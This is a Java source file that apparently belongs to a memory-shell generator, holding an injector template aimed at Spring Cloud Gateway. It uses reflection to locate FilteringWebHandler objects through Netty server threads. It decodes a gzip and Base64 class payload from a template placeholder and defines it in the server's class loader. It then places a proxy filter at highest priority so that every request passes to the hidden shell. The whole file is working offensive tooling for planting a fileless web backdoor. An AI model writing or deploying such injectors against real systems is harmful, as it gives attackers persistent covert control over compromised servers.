package com.noone.javagen.injector;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationHandler;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.lang.reflect.Modifier;
import java.lang.reflect.Proxy;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Collections;
import java.util.IdentityHashMap;
import java.util.List;
import java.util.Set;
import java.util.zip.GZIPInputStream;

public class ScgGlobalFilterInjector implements InvocationHandler {

    private static String msg = "";
    private static boolean ok = false;

    private Object shell;

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public String getUrlPattern() {
        return "{{urlPattern}}";
    }

    public ScgGlobalFilterInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] scg global filter ready" : "[-] FilteringWebHandler not found";
        } catch (Throwable t) {
            msg = "[-] scg global filter inject failed: " + t.getClass().getName() + ": " + t.getMessage();
        }
        ok = true;
    }

    private ScgGlobalFilterInjector(Object shell) {
        this.shell = shell;
    }

    public String toString() {
        return msg;
    }

    @Override
    public Object invoke(Object proxy, Method method, Object[] args) throws Throwable {
        if (method == null) {
            return null;
        }
        String name = method.getName();
        if ("equals".equals(name) && args != null && args.length == 1) {
            return Boolean.valueOf(proxy == args[0]);
        }
        if ("hashCode".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(System.identityHashCode(proxy));
        }
        if ("toString".equals(name) && (args == null || args.length == 0)) {
            return "ScgGlobalFilterProxy[" + getClassName() + "]";
        }
        if ("getOrder".equals(name) && (args == null || args.length == 0)) {
            return Integer.valueOf(Integer.MIN_VALUE);
        }
        if ("filter".equals(name) && args != null && args.length == 2) {
            Object exchange = args[0];
            Object chain = args[1];
            Object[] monoHolder = new Object[1];
            if (shell != null && shell.equals(new Object[]{"scg_filter", exchange, monoHolder})
                    && monoHolder[0] != null) {
                return monoHolder[0];
            }
            try {
                Method filterMethod = chain.getClass().getMethod("filter", new Class[]{method.getParameterTypes()[0]});
                filterMethod.setAccessible(true);
                return filterMethod.invoke(chain, new Object[]{exchange});
            } catch (InvocationTargetException e) {
                throw e.getTargetException();
            }
        }
        return null;
    }

    public boolean inject() throws Exception {
        List<Object> handlers = findFilteringWebHandlers();
        if (handlers.isEmpty()) {
            return false;
        }
        boolean injected = false;
        for (int i = 0; i < handlers.size(); i++) {
            Object handler = handlers.get(i);
            ClassLoader cl = handler.getClass().getClassLoader();
            Object shellInstance = loadShell(cl);
            if (injectIntoFilteringWebHandler(handler, cl, shellInstance)) {
                injected = true;
            }
        }
        return injected;
    }

    @SuppressWarnings({"unchecked", "rawtypes"})
    private boolean injectIntoFilteringWebHandler(Object handler, ClassLoader cl, Object shellInstance) throws Exception {
        Field globalFiltersField = findField(handler.getClass(), "globalFilters");
        if (globalFiltersField == null) {
            return false;
        }
        globalFiltersField.setAccessible(true);
        Object currentObj = globalFiltersField.get(handler);
        if (!(currentObj instanceof List)) {
            return false;
        }
        List current = (List) currentObj;
        for (int i = 0; i < current.size(); i++) {
            Object item = current.get(i);
            if (item != null && Proxy.isProxyClass(item.getClass())
                    && Proxy.getInvocationHandler(item) instanceof ScgGlobalFilterInjector) {
                return true;
            }
        }
        Class<?> gwFilterIface = Class.forName("org.springframework.cloud.gateway.filter.GatewayFilter", false, cl);
        Class<?> orderedIface = Class.forName("org.springframework.core.Ordered", false, cl);
        Object proxy = Proxy.newProxyInstance(cl, new Class[]{gwFilterIface, orderedIface},
                new ScgGlobalFilterInjector(shellInstance));
        List updated = new ArrayList(current.size() + 1);
        updated.add(proxy);
        updated.addAll(current);
        setFieldValue(handler, globalFiltersField, updated);
        return true;
    }

    private List<Object> findFilteringWebHandlers() {
        List<Object> found = new ArrayList<Object>();
        Set<Object> visited = Collections.newSetFromMap(new IdentityHashMap<Object, Boolean>());
        Set<Thread> threads = Thread.getAllStackTraces().keySet();
        for (Thread thread : threads) {
            if (thread == null || !thread.getClass().getName().contains("NettyWebServer")) {
                continue;
            }
            Object nettyWebServer = getFieldValue(thread, "this$0");
            Object adapter = getFieldValue(nettyWebServer, "handler");
            if (adapter == null) adapter = getFieldValue(nettyWebServer, "handlerAdapter");
            Object httpHandler = getFieldValue(adapter, "httpHandler");
            scanWebHandlerTree(httpHandler, found, visited);
        }
        return found;
    }

    private void scanWebHandlerTree(Object node, List<Object> found, Set<Object> visited) {
        if (node == null || !visited.add(node)) {
            return;
        }
        if ("org.springframework.cloud.gateway.handler.FilteringWebHandler".equals(node.getClass().getName())) {
            found.add(node);
            return;
        }
        Object delegate = getFieldValue(node, "delegate");
        if (delegate != null) scanWebHandlerTree(delegate, found, visited);
        Object handler = getFieldValue(node, "handler");
        if (handler != null) scanWebHandlerTree(handler, found, visited);
        Object webHandlers = getFieldValue(node, "handlerMappings");
        if (webHandlers instanceof List) {
            List<?> list = (List<?>) webHandlers;
            for (int i = 0; i < list.size(); i++) {
                scanWebHandlerTree(list.get(i), found, visited);
            }
        }
        Object urlMap = getFieldValue(node, "urlMap");
        if (urlMap instanceof java.util.Map) {
            for (Object v : ((java.util.Map<?, ?>) urlMap).values()) {
                scanWebHandlerTree(v, found, visited);
            }
        }
    }

    private Object loadShell(ClassLoader cl) throws Exception {
        Class<?> clazz;
        try {
            clazz = cl.loadClass(getClassName());
        } catch (Throwable ignored) {
            byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
            Method defineClass = ClassLoader.class.getDeclaredMethod(
                    "defineClass", new Class[]{byte[].class, Integer.TYPE, Integer.TYPE});
            defineClass.setAccessible(true);
            clazz = (Class<?>) defineClass.invoke(cl, new Object[]{raw, Integer.valueOf(0), Integer.valueOf(raw.length)});
        }
        return clazz.newInstance();
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) return null;
        Field f = findField(target.getClass(), name);
        if (f == null) return null;
        try {
            f.setAccessible(true);
            return f.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field f, Object val) throws Exception {
        f.setAccessible(true);
        if (Modifier.isFinal(f.getModifiers())) {
            try {
                Field mod = Field.class.getDeclaredField("modifiers");
                mod.setAccessible(true);
                mod.setInt(f, f.getModifiers() & ~Modifier.FINAL);
            } catch (Throwable ignored) {
            }
        }
        f.set(target, val);
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }
}
